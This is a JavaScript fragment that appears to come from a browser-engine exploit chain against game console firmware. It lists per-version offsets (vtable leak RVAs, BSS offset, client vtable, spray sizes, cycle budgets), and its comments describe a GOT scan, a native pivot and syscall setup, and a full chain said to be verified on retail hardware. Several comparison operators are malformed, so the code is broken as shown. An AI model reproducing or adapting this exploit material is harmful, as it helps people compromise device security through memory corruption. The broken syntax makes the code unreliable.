//#region FontRanges native entry 
// Reads for locate_stage + the 64 KiB GOT scan + the native pivot/syscall setup 
// consume more than the old 160 P45 cycles; 256 leaves headroom without tripling canvas count. 
// Per-firmware constants. The 14.00 values were measured on a retail 14.00 
// console (2026-12-22) relative to the module base leaked by the corrupted 
// object's vtable; that base was cross-confirmed by two independent 
// client-vtable matches (the CSSFontFaceSet client vtable  
// module+wk_fake_client_vtable, and the FontFace wrapper client vtable  
// module+wk_client_ap), so the RVAs are KASLR-stable. 
// FR_V_RVA(14.00) = leaked vtable - module base. 
// FR_FUNCTION_AP_RVA(14.00) = observer-wrapper REAL-K-0x0 leak - module base. 
// FR_BSS_OFF: the 14.22 value was verified working on 14.00 (ZERO-RUN found, 
// full chain completed), so it stays shared. 
const FR_FW = (typeof impl ! 'undefined' && 'firmware' in impl) ? String(impl.firmware) : '14.22'; 
const FR_IS_1400 = FR_FW = '14.00' || FR_FW = '14.10'; 
const FR_IS_1440 = FR_FW = '14.40' || FR_FW = '14.42'; 
// 14.40/14.42: larger keep window and cycle budget so the CSSFontFaceSet has more bucket slots before the no-observer abort. 
const FR_MAX_CYCLES = FR_IS_1440 ? 320 : 256; 
const FR_SPRAY_KEEP = FR_IS_1440 ? 12 : 8; 
const FR_V_RVA = FR_IS_1440 ? 0x03198de8 : FR_IS_1400 ? 0x03180c10 : 0x071a08f0; 
const FR_BSS_OFF = 0x200100; // verified working on 14.00 as well 
const FR_CLIENT_VT_RVA = (typeof impl ! 'undefined' && 'wk_fake_client_vtable' in impl) 
? impl.wk_fake_client_vtable 
: 0x726d908; 
const FR_FUNCTION_AP_RVA = FR_IS_1440 ? 0x031626f0 : FR_IS_1400 ? 0x0314c8f0 : 0x716a6f0; 
const FR_ZERO_SCAN_OFF = 0x320;